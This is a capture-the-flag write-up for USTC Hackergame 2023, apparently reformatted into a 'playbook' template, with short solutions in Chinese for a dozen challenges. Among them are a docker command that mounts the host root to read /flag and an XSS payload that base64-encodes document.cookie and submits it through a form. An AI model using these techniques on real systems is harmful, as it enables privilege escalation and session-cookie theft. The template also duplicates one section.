# Hackergame 2023 解题报告 by piscesciurus

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4694C9ECB5226715`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/piscesciurus/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/piscesciurus/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

那么就发出很大的声音掩盖过去吧！* https://cnhktrz3k5nc.hack-challenge.lug.ustc.edu.cn:13202/?similarity=114514

## Concept

那么就发出很大的声音掩盖过去吧！* https://cnhktrz3k5nc.hack-challenge.lug.ustc.edu.cn:13202/?similarity=114514

## Objective

Reproduce the documented solution for Hackergame 2023 解题报告 by piscesciurus and recover the flag.

## Prerequisites

- Install: sudo apt install openvpn libnetfilter-queue-dev # Debian bookworm版本的包名; pip install scapy NetfilterQueue

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 更深更暗
- Git? Git!
- 组委会模拟器
- JSON ⊂ YAML?

## Tools

netcat, python, file, john, git, docker, z3

## Phases

### analysis: 更深更暗

这么重要的端口号，用在这么简单的题目上真的好吗？* 啊这，原来只要全选复制就能拿到，我滚了好久，扒了源码才做出来。

```javascript
`<REDACTED_FLAG>
```

### analysis: Git? Git!

Git好兄弟，有隐私信息它是真泄露，有重要文件它是真删除。* 以为会更难一些，所以直接遍历了所有存在于仓库中的文件。

```bash
git cat-file --batch --batch-all-objects | grep --text flag
```

### analysis: 组委会模拟器

高频率星球近期频发外星人绑架事件，各位有什么头猪吗？* 可能是最短的脚本？ window.find的作用是模拟Ctrl+F，因为实在太没用还是个非标准函数而无人问津，却意外地在这里方便了脚本的编写，以至于都不需要类名。我知道这个函数是因为在研究为什么可以被Ctrl+F展开时，发现了hidden="until-found"属性。

```javascript
setInterval(() => find('hack[', 1, 0, 1) && getSelection().focusNode.parentElement.click(), 50)
```

### analysis: JSON ⊂ YAML?

明明搜到的也是这篇文章，但就是眼瞎没看到1e2，但是看到了NO，所以写了NaN（这都什么逻辑）。

**Expected:** {"":0,"":NaN}

### analysis: 赛博井字棋

啊这，原来只要开两个窗口就能吃子。难怪我想不出怎么搞TOCTTOU攻击。

```javascript
board.map(x => x.fill(0))
```

### analysis: HTTP集邮册

现在，闭上眼睛，想象小狐狸在HTTP世界里寻找能让nginx返回任意状态码的请求头……* 无状态码： 100： 200： 206： 304： 400： 404： 405： 412： 414： 416： 501： 505： 因为以为GET不能携带数据，无法触发413，所以在13种可能得到的状态码中唯独漏掉了这一种，为之后搞定了iptables却搞不定POST埋下了伏笔。 这天晚上，我做了个梦，梦到nginx有个自定义请求头X-Response-Code，能让服务器返回指定的状态码。晚安，玛卡巴卡。

Documented artifact:
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Range: bytes=114-514\r\n\r\n

**Expected:** GET /\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Expect: 100-continue\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:03:04 GMT\r\n\r\n
...
114514
...
GET /114514 HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
POST / HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
If-Match: 114514\r\n\r\n
...
GET /114514/114514/114514（此处省略114514个114514） HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Transfer-Encoding: 114514\r\n\r\n
...
GET / HTTP/2.0\r\n
Host: 114514.com\r\n\r\n

### analysis: HTTP集邮册 (command 2)

现在，闭上眼睛，想象小狐狸在HTTP世界里寻找能让nginx返回任意状态码的请求头……* 无状态码： 100： 200： 206： 304： 400： 404： 405： 412： 414： 416： 501： 505： 因为以为GET不能携带数据，无法触发413，所以在13种可能得到的状态码中唯独漏掉了这一种，为之后搞定了iptables却搞不定POST埋下了伏笔。 这天晚上，我做了个梦，梦到nginx有个自定义请求头X-Response-Code，能让服务器返回指定的状态码。晚安，玛卡巴卡。

Documented artifact:
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Range: bytes=114514-114514\r\n\r\n

**Expected:** GET /\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Expect: 100-continue\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:03:04 GMT\r\n\r\n
...
114514
...
GET /114514 HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
POST / HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
If-Match: 114514\r\n\r\n
...
GET /114514/114514/114514（此处省略114514个114514） HTTP/1.1\r\n
Host: 114514.com\r\n\r\n
...
GET / HTTP/1.1\r\n
Host: 114514.com\r\n
Transfer-Encoding: 114514\r\n\r\n
...
GET / HTTP/2.0\r\n
Host: 114514.com\r\n\r\n

### analysis: 🪐 高频率星球

安装了asciinema，但只用来观赏，不知道有cat子命令。 因为没有过滤CR以及空行等等细节原因，没复原出正确的SHA-256，但能运行出正确的flag，也够了。

```python
from itertools import islice
import json
s = ""
for l in islice(open("asciinema_restore.cast"), 38, 1884):
    s += json.loads(l)[2]
s = s.partition("\x1b[7m(END)")[0]
s = s.replace("\x1b[7mflag.js\x1b[27m\x1b[K", ":\x1b[K")
s = s.replace(":\x1b[K\r\x1b[K \x1b[KESC\b\b\bESC\x1b[K[\b[\x1b[K6\b6\x1b[K~\b~\r\x1b[K", "")
open("asciinema_restore.js", "w").write(s)
```

### flag_recovery: 为什么要打开/flag 😡 / LD_PRELOAD, love!

为什么要参加Hackergame😡为什么要打开题目😡为什么要下载附件😡为什么要提交flag😡*

```bash
musl-gcc -static 😡.c
```

### analysis: Docker for Everyone

Google is all you need.*

```bash
docker run -itv /:/a alpine cat /a$(readlink /flag)
```

### analysis: 🪐 流式星球

嫌OpenCV太大，叫GPT写了个用pygame的宽度调教程序。程序好像有点问题，但也调出来了。赛后才想起来OpenCV有滑动条会好用些，不用全靠自己搞上下左右按键交互。

```python
import pygame
import numpy as np

a = np.fromfile("video.bin", dtype=np.uint8).reshape((-1, 3))[:114514]
w = 640

pygame.init()
screen = pygame.display.set_mode((800, 600))
pygame.key.set_repeat(200, 50)
while True:
    event = pygame.event.wait()
    if event.type == pygame.QUIT:
        pygame.quit()
        break
    elif event.type == pygame.KEYDOWN:
        w += (event.key == pygame.K_RIGHT) - (event.key == pygame.K_LEFT)
        w += ((event.key == pygame.K_UP) - (event.key == pygame.K_DOWN)) * 10
    elif event.type == pygame.MOUSEMOTION:
        continue
    pygame.display.set_caption(f"video {w = }")
    screen.fill((255, 255, 255))
    screen.blit(pygame.surfarray.make_surface(
        np.moveaxis(np.resize(a, (600, w, 3)), 0, 1)
    ), (0, 0))
    pygame.display.flip()
```

### analysis: 微积分计算小练习2.0

毕竟正常人怎么可能留 这种评论嘛！* 我是谁？我在哪？要干嘛？然后发现"+114514+"成功了，难绷。 连函数调用需要的括号都被过滤了，25字符什么都做不到。就在为\74"+location["hash"]+"\76以壹字节略微超出限制，还无法注入空格而发愁时，发现了location URL字符串硬塞也能塞进属性里。 那么接下来就是典中典了。评论\74img "+location+"\76，然后让bot浏览下面的网页。 想到解法时比赛平台已经关闭了。不过好像虽然比赛平台关闭了，但是202.38.93.111还在。但是我把IP弄丢了。安然入眠。 因为调试时设置了document.cookie，从这题开始，我的浏览器给202.38.93.111发的HTTP请求里就一直带着Cookie: flag=114514的标头，不管哪题都是。

```javascript
open("http://web/result#/src/onerror=comment[1].value=btoa(document.cookie).slice(0,25),document.forms[0].submit()")
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/piscesciurus/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/piscesciurus/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
